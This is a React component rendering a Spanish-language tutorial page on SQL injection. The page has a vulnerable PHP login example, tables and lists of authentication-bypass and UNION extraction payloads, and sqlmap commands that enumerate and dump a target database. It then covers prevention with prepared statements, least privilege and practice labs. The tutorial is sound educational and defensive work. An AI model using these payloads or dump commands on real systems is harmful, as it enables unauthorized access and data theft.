// frontend/src/components/Hackademy/pages/SQL.jsx
import React, { useState } from 'react';
import './pages.css';

const SQL = () => {
  const [copied, setCopied] = useState('');

  const handleCopy = (text, id) => {
    navigator.clipboard.writeText(text);
    setCopied(id);
    setTimeout(() => setCopied(''), 2000);
  };

  return (
    <div className="tutorial-page">
      {/* Header */}
      <header className="tutorial-header">
        <div className="breadcrumb">
          <a href="/hackademy">Hackademy</a> &gt; Web &gt; SQL Injection
        </div>
        <h1 className="tutorial-title">SQL Injection</h1>
        <p className="tutorial-subtitle">
          Identificación, explotación y prevención de vulnerabilidades de inyección SQL
        </p>
        <div className="tutorial-meta">
          <span>🕒 15 min lectura</span>
          <span>👤 @y3rm4n</span>
          <span>🏷️ Web, Database, SQLi, Hacking</span>
        </div>
      </header>

      {/* Contenido principal */}
      <main className="tutorial-content">
        
        <div className="warning-box">
          <strong>⚠️ ADVERTENCIA LEGAL:</strong> Este tutorial es solo con fines educativos. 
          Solo prueba vulnerabilidades en sistemas que tengas permiso explícito para testear.
        </div>

        {/* METÁFORA INICIAL - PARA FACILITAR LA COMPRENSIÓN */}
        <h2>🧠 Entendiendo SQL Injection con una metáfora</h2>
        <p>
          Imagina que vas a un edificio de oficinas y en la entrada hay un <strong>interfono con un teclado numérico</strong>. 
          Normalmente, marcas el número de la persona que quieres visitar (por ejemplo, 1234) y el sistema te conecta con ella.
        </p>
        <p>
          Pero resulta que el interfono tiene un fallo: si en lugar de marcar un número, escribes 
          <strong>"1234 O ignora el código y abre la puerta"</strong>, el sistema interpreta esa frase como si fuera 
          parte de las instrucciones y te abre la puerta directamente.
        </p>
        <p>
          Eso es exactamente lo que hace SQL Injection. La aplicación construye una frase (consulta SQL) 
          combinando lo que tú escribes con instrucciones fijas. Si no separa correctamente lo que es 
          <strong> dato</strong> de lo que es <strong>instrucción</strong>, puedes engañar al sistema para que ejecute comandos que no debería.
        </p>

        <div className="note-box">
          <strong>📌 Relación metáfora - realidad:</strong>
          <ul style={{ marginTop: '0.5rem' }}>
            <li><strong>Interfono con teclado</strong> → Aplicación web con formulario</li>
            <li><strong>Marcar 1234</strong> → Introducir usuario/contraseña normal</li>
            <li><strong>"1234 O ignora el código y abre"</strong> → Payload SQL injection</li>
            <li><strong>El interfono interpreta la frase completa</strong> → La aplicación concatena sin sanitizar</li>
            <li><strong>Abrir la puerta</strong> → Bypass de autenticación o extracción de datos</li>
            <li><strong>Acceder a todas las oficinas</strong> → Obtener acceso a toda la base de datos</li>
          </ul>
        </div>

        {/* CONTENIDO TÉCNICO ORIGINAL - MEJORADO PERO MANTENIENDO ESTRUCTURA */}
        <h2>¿Qué es SQL Injection?</h2>
        <p>
          SQL Injection (SQLi) es una vulnerabilidad de seguridad web que permite a un atacante 
          interferir con las consultas que una aplicación realiza a su base de datos. 
          Es una de las vulnerabilidades más críticas según OWASP Top 10.
        </p>

        <p>
          Ocurre cuando una aplicación toma datos de usuario (como entradas de formularios) 
          y los concatena directamente en consultas SQL sin validación ni sanitización.
        </p>

        <div className="note-box">
          <strong>📊 Estadística:</strong> Según estudios, más del 30% de aplicaciones web 
          tienen al menos una vulnerabilidad SQLi detectable.
        </div>

        <h2>Mecanismo de la inyección</h2>
        <p>Imagina un formulario de login que construye esta consulta:</p>
        
        <div className="code-block">
          <div className="code-header">
            <span>Código PHP vulnerable</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy(`$username = $_POST['username'];\n$password = $_POST['password'];\n$query = "SELECT * FROM users WHERE username = '$username' AND password = '$password'";`, 'code1')}
            >
              {copied === 'code1' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`$username = $_POST['username'];
$password = $_POST['password'];
$query = "SELECT * FROM users WHERE username = '$username' AND password = '$password'";`}
          </code></pre>
        </div>

        <p>Si un usuario ingresa:</p>
        
        <div className="code-block">
          <div className="code-header">
            <span>Payload básico</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy(`admin' --`, 'code2')}
            >
              {copied === 'code2' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>admin' --</code></pre>
        </div>

        <p>La consulta resultante sería:</p>
        
        <div className="code-block">
          <div className="code-header">
            <span>Consulta SQL resultante</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy(`SELECT * FROM users WHERE username = 'admin' --' AND password = 'cualquiercosa'`, 'code3')}
            >
              {copied === 'code3' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`SELECT * FROM users WHERE username = 'admin' --' AND password = 'cualquiercosa'`}
          </code></pre>
        </div>

        <div className="tip-box">
          <strong>💡 Explicación:</strong> Los guiones <code>--</code> son comentarios en SQL, 
          así que todo lo que sigue es ignorado. Esto permite hacer login como "admin" sin contraseña.
        </div>

        <h2>Tipos de SQL Injection</h2>
        
        <div className="tutorial-table">
          <table>
            <thead>
              <tr>
                <th>Tipo</th>
                <th>Descripción</th>
                <th>Payload Ejemplo</th>
                <th>Detección</th>
              </tr>
            </thead>
            <tbody>
              <tr>
                <td><strong>Error-based</strong></td>
                <td>Basado en mensajes de error del servidor</td>
                <td><code>' AND 1=CONVERT(int,@@version)--</code></td>
                <td>Fácil</td>
              </tr>
              <tr>
                <td><strong>Union-based</strong></td>
                <td>Usa UNION para extraer datos</td>
                <td><code>' UNION SELECT username, password FROM users--</code></td>
                <td>Media</td>
              </tr>
              <tr>
                <td><strong>Blind Boolean</strong></td>
                <td>Sin mensajes de error (true/false)</td>
                <td><code>' AND SUBSTRING((SELECT password FROM users LIMIT 1),1,1)='a'--</code></td>
                <td>Difícil</td>
              </tr>
              <tr>
                <td><strong>Time-based</strong></td>
                <td>Usa retrasos para confirmar</td>
                <td><code>' OR IF(1=1,SLEEP(5),0)--</code></td>
                <td>Difícil</td>
              </tr>
            </tbody>
          </table>
        </div>

        <h2>Payloads Comunes</h2>
        
        <h3>Bypass de autenticación</h3>
        <div className="code-block">
          <div className="code-header">
            <span>Payloads para login</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy(`admin' OR '1'='1\nadmin'--\n' OR 1=1--\n' OR '1'='1'--\n' OR 1=1#`, 'code4')}
            >
              {copied === 'code4' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`admin' OR '1'='1
admin'--
' OR 1=1--
' OR '1'='1'--
' OR 1=1#`}
          </code></pre>
        </div>

        <h3>Extracción de información</h3>
        <div className="code-block">
          <div className="code-header">
            <span>Payloads para enumeración</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy(`' UNION SELECT username, password FROM users--\n' UNION SELECT @@version, NULL--\n' UNION SELECT table_name, NULL FROM information_schema.tables--`, 'code5')}
            >
              {copied === 'code5' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`' UNION SELECT username, password FROM users--
' UNION SELECT @@version, NULL--
' UNION SELECT table_name, NULL FROM information_schema.tables--`}
          </code></pre>
        </div>

        <h2>Herramientas Automatizadas</h2>
        
        <h3>SQLMap</h3>
        <p>SQLMap es la herramienta más completa para detectar y explotar SQL Injection.</p>
        
        <div className="code-block">
          <div className="code-header">
            <span>Comandos SQLMap</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy(`# Detectar vulnerabilidad\nsqlmap -u "http://target.com/page.php?id=1"\n\n# Listar bases de datos\nsqlmap -u "http://target.com/page.php?id=1" --dbs\n\n# Listar tablas\nsqlmap -u "http://target.com/page.php?id=1" -D database --tables\n\n# Volcar datos\nsqlmap -u "http://target.com/page.php?id=1" -D database -T users --dump\n\n# Con petición POST\nsqlmap -u "http://target.com/login.php" --data="user=admin&pass=test"`, 'code6')}
            >
              {copied === 'code6' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# Detectar vulnerabilidad
sqlmap -u "http://target.com/page.php?id=1"

# Listar bases de datos
sqlmap -u "http://target.com/page.php?id=1" --dbs

# Listar tablas
sqlmap -u "http://target.com/page.php?id=1" -D database --tables

# Volcar datos
sqlmap -u "http://target.com/page.php?id=1" -D database -T users --dump

# Con petición POST
sqlmap -u "http://target.com/login.php" --data="user=admin&pass=test"`}
          </code></pre>
        </div>

        <h3>Otras herramientas</h3>
        <ul>
          <li><strong>Burp Suite</strong> - Interceptar y modificar peticiones manualmente</li>
          <li><strong>jSQL Injection</strong> - Herramienta Java con interfaz gráfica</li>
          <li><strong>Havij</strong> - Herramienta automatizada (Windows)</li>
        </ul>

        <h2>Prevención de SQL Injection</h2>
        
        <div className="warning-box">
          <strong>🚫 REGLA DE ORO: NUNCA CONFÍES EN LA ENTRADA DEL USUARIO</strong>
        </div>

        <h3>1. Prepared Statements (Recomendado)</h3>
        <p>Separar el código SQL de los datos mediante parámetros:</p>
        
        <div className="code-block">
          <div className="code-header">
            <span>PHP con PDO</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy(`$stmt = $pdo->prepare("SELECT * FROM users WHERE username = :username AND password = :password");\n$stmt->execute(['username' => $username, 'password' => $password]);`, 'code7')}
            >
              {copied === 'code7' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`$stmt = $pdo->prepare("SELECT * FROM users WHERE username = :username AND password = :password");
$stmt->execute(['username' => $username, 'password' => $password]);`}
          </code></pre>
        </div>

        <div className="code-block">
          <div className="code-header">
            <span>Python con SQLAlchemy</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy(`result = db.session.execute(\n    text("SELECT * FROM users WHERE username = :username"),\n    {"username": username}\n)`, 'code8')}
            >
              {copied === 'code8' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`result = db.session.execute(
    text("SELECT * FROM users WHERE username = :username"),
    {"username": username}
)`}
          </code></pre>
        </div>

        <h3>2. Validación y Sanitización</h3>
        <ul>
          <li>Validar tipos de datos esperados (enteros, emails, etc.)</li>
          <li>Usar whitelist de caracteres permitidos</li>
          <li>Limitar longitud de entradas</li>
          <li>Escapar caracteres especiales (solo como último recurso)</li>
        </ul>

        <h3>3. Principio de Menor Privilegio</h3>
        <p>La cuenta de base de datos usada por la aplicación debe tener solo los privilegios necesarios:</p>
        
        <div className="code-block">
          <div className="code-header">
            <span>MySQL - Privilegios mínimos</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy(`CREATE USER 'app_user'@'localhost' IDENTIFIED BY 'StrongPassword123!';\nGRANT SELECT, INSERT, UPDATE ON app_db.* TO 'app_user'@'localhost';\n# NUNCA GRANT ALL PRIVILEGES`, 'code9')}
            >
              {copied === 'code9' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`CREATE USER 'app_user'@'localhost' IDENTIFIED BY 'StrongPassword123!';
GRANT SELECT, INSERT, UPDATE ON app_db.* TO 'app_user'@'localhost';
-- NUNCA USAR: GRANT ALL PRIVILEGES ON *.* TO 'app_user'`}
          </code></pre>
        </div>

        <h3>4. Otras medidas defensivas</h3>
        <ul>
          <li>Implementar WAF (Web Application Firewall)</li>
          <li>Ocultar mensajes de error detallados en producción</li>
          <li>Usar ORM (Object Relational Mapping) correctamente</li>
          <li>Realizar pentesting y auditorías regulares</li>
          <li>Monitorizar logs en busca de patrones sospechosos</li>
        </ul>

        <h2>Laboratorios de Práctica</h2>
        <ul>
          <li>
            <a href="https://portswigger.net/web-security/sql-injection" target="_blank" rel="noopener noreferrer">
              PortSwigger Web Security Academy
            </a> - Laboratorios gratuitos
          </li>
          <li>
            <a href="https://github.com/Audi-1/sqli-labs" target="_blank" rel="noopener noreferrer">
              SQLi Labs
            </a> - Entorno local para practicar
          </li>
          <li>
            <a href="https://www.hacksplaining.com/exercises/sql-injection" target="_blank" rel="noopener noreferrer">
              Hacksplaining
            </a> - Ejercicios interactivos
          </li>
          <li>
            <a href="https://tryhackme.com/room/sqlilab" target="_blank" rel="noopener noreferrer">
              TryHackMe - SQL Injection Lab
            </a>
          </li>
        </ul>

        <h2>Recursos Adicionales</h2>
        <ul>
          <li>
            <a href="https://owasp.org/www-community/attacks/SQL_Injection" target="_blank" rel="noopener noreferrer">
              OWASP SQL Injection Guide
            </a>
          </li>
          <li>
            <a href="https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html" target="_blank" rel="noopener noreferrer">
              OWASP Prevention Cheat Sheet
            </a>
          </li>
          <li>
            <a href="https://github.com/payloadbox/sql-injection-payload-list" target="_blank" rel="noopener noreferrer">
              Lista completa de payloads SQLi
            </a>
          </li>
          <li>
            <a href="https://www.sqlinjection.net/" target="_blank" rel="noopener noreferrer">
              SQL Injection Knowledge Base
            </a>
          </li>
        </ul>

        <div className="tip-box">
          <strong>✅ Checklist para desarrolladores:</strong>
          <ul>
            <li>☐ Usar prepared statements en todas las consultas</li>
            <li>☐ Validar y sanitizar todas las entradas</li>
            <li>☐ Aplicar mínimo privilegio en BD</li>
            <li>☐ Ocultar errores de BD en producción</li>
            <li>☐ Implementar WAF</li>
            <li>☐ Realizar pruebas de penetración periódicas</li>
          </ul>
        </div>

      </main>

      {/* Navegación */}
      <footer className="tutorial-navigation">
        <a href="/hackademy" className="nav-button prev">
          ← Volver a Hackademy
        </a>
        <a href="/hackademy/xss" className="nav-button next">
          XSS Cross Site Scripting →
        </a>
      </footer>
    </div>
  );
};

export default SQL;